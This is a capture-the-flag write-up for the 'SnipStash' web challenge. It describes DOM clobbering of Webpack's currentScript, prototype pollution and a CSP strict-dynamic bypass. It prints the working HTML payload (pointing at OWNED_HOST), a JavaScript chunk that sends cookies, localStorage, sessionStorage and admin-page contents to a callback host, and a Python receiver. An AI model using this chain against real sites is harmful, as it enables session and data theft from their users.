# Writeup — SnipStash (Web, 473 pts)

> **Source:** [krauq — BackdoorCTF 2026](https://ctf.krauq.com/backdoorctf-2026) (community writeup).
> Text and code are the author's; only paths and local-run notes were adapted to this archive.

- **Challenge:** Web / SnipStash — 473 pts, 119 solves · [`../description.md`](../description.md)
- **Handout:** none shipped with the challenge (see `../description.md` for any external links)
- **Local instance:** `http://127.0.0.1:6017` — original endpoint is offline; see [`../recreate/`](../recreate)
- **Run it:** `cd "Web/SnipStash/recreate" && docker compose up --build` (collector: `python3 collector/collector.py`)

---

## Description

Users can share an HTML snippet preview with an admin. The admin has a flag in browser storage.

## Solution

The preview reflected an image named `currentScript` before Webpack booted. Webpack read `document.currentScript.src` without checking its element type, so the image clobbered the public path. An input named `__proto__[widgets][enabled]` polluted the feature flags and activated a dormant widget loader. The trusted bundle fetched `widget.chunk.js` from the controlled origin; CSP `strict-dynamic` allowed it.

The replacement chunk read `localStorage.flag` and sent it to a temporary receiver.

**Process**

1. Inspect the page bundle and CSP. The preview reflects sanitized HTML before the nonce-bearing Webpack bundle boots. The sanitizer keeps an image named `currentScript` and an input named `__proto__[widgets][enabled]`.
2. Webpack reads `document.currentScript.src` without checking that the element is a script. The named image clobbers the property and makes Webpack derive its chunk base URL from the image's attacker-controlled `src`.
3. The bundle parses bracketed input names into a plain object. The `__proto__` path sets `Object.prototype.widgets.enabled`, turning on a dormant widget loader. That trusted loader requests `widget.chunk.js` from the poisoned public path, and CSP `strict-dynamic` permits it.
4. Serve a replacement chunk that reads the reviewer's `localStorage.flag` and reports it to the callback. One `/report` visit fetched the chunk; the received value was accepted by the platform.

The reported preview used these two elements:

````html
<img name="currentScript" src="https://OWNED_HOST/seed.js">
<input name="__proto__[widgets][enabled]" value="1">
``` The bot visited after one report, the receiver got the value, and the first platform submission was correct. The callback host below is a placeholder filled by the receiver at runtime.

Uses the snippet rendering bug to read protected content and send it to the callback.

```javascript
(function(){
  const base=__CALLBACK_ORIGIN__;
  function send(label,value){
    try{new Image().src=base+'/hit?d='+encodeURIComponent(label+':'+String(value).slice(0,3000));}catch(e){}
  }
  send('cookie_root',document.cookie);
  try{send('localStorage',JSON.stringify(localStorage));}catch(e){send('localStorage_error',e.name)}
  try{send('sessionStorage',JSON.stringify(sessionStorage));}catch(e){send('sessionStorage_error',e.name)}
  const old=location.href;
  for(const path of ['/admin','/flag','/secret','/api/flag','/review','/bot']){
    try{history.replaceState({},'',path);send('cookie_'+path,document.cookie);}catch(e){}
  }
  try{history.replaceState({},'',old)}catch(e){}
  for(const path of ['/admin','/flag','/secret','/api/flag','/api/me']){
    fetch(path,{credentials:'include'}).then(r=>r.text().then(t=>send('fetch_'+path,r.status+':'+t.slice(0,2000)))).catch(e=>send('fetch_error_'+path,e.name));
  }
  (self.webpackChunk=self.webpackChunk||[]).push([[303],{315:function(m,e){e.render=function(){}}}]);
})();
````

Serves the challenge payload and receives its callback data.

```python
"""Private challenge-owned JS and callback receiver for SnipStash."""
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from urllib.parse import parse_qs, urlsplit
import json
import os
import time

ROOT = Path(__file__).resolve().parent
HOST = ROOT / "mythos_host.secret.txt"
HITS = ROOT / "mythos_hits.secret.jsonl"

class Handler(BaseHTTPRequestHandler):
    def log_message(self, *_args):
        pass

    def do_GET(self):
        path = urlsplit(self.path)
        if path.path == "/ping":
            body = b"ready\n"
            content_type = "text/plain"
        elif path.path == "/widget.chunk.js":
            host = HOST.read_text().strip()
            js = (ROOT / "mythos_payload.js").read_text().replace("__CALLBACK_ORIGIN__", json.dumps(host))
            body = js.encode()
            content_type = "application/javascript"
        elif path.path == "/hit":
            value = parse_qs(path.query, keep_blank_values=True).get("d", [""])[0]
            row = {"time": time.time(), "value": value[:4096], "referer": self.headers.get("Referer", "")[:512]}
            flags = os.O_WRONLY | os.O_CREAT | os.O_APPEND | getattr(os, "O_NOFOLLOW", 0)
            fd = os.open(HITS, flags, 0o600)
            try:
                os.fchmod(fd, 0o600)
                os.write(fd, (json.dumps(row) + "\n").encode())
                os.fsync(fd)
            finally:
                os.close(fd)
            body = b""
            content_type = "text/plain"
        else:
            self.send_error(404)
            return
        self.send_response(200)
        self.send_header("Content-Type", content_type)
        self.send_header("Cache-Control", "no-store")
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

if __name__ == "__main__":
    os.umask(0o077)
    ThreadingHTTPServer(("127.0.0.1", 8767), Handler).serve_forever()
```

**Flag:** `flag{the_more_you_larp_the_less_you_larp}`
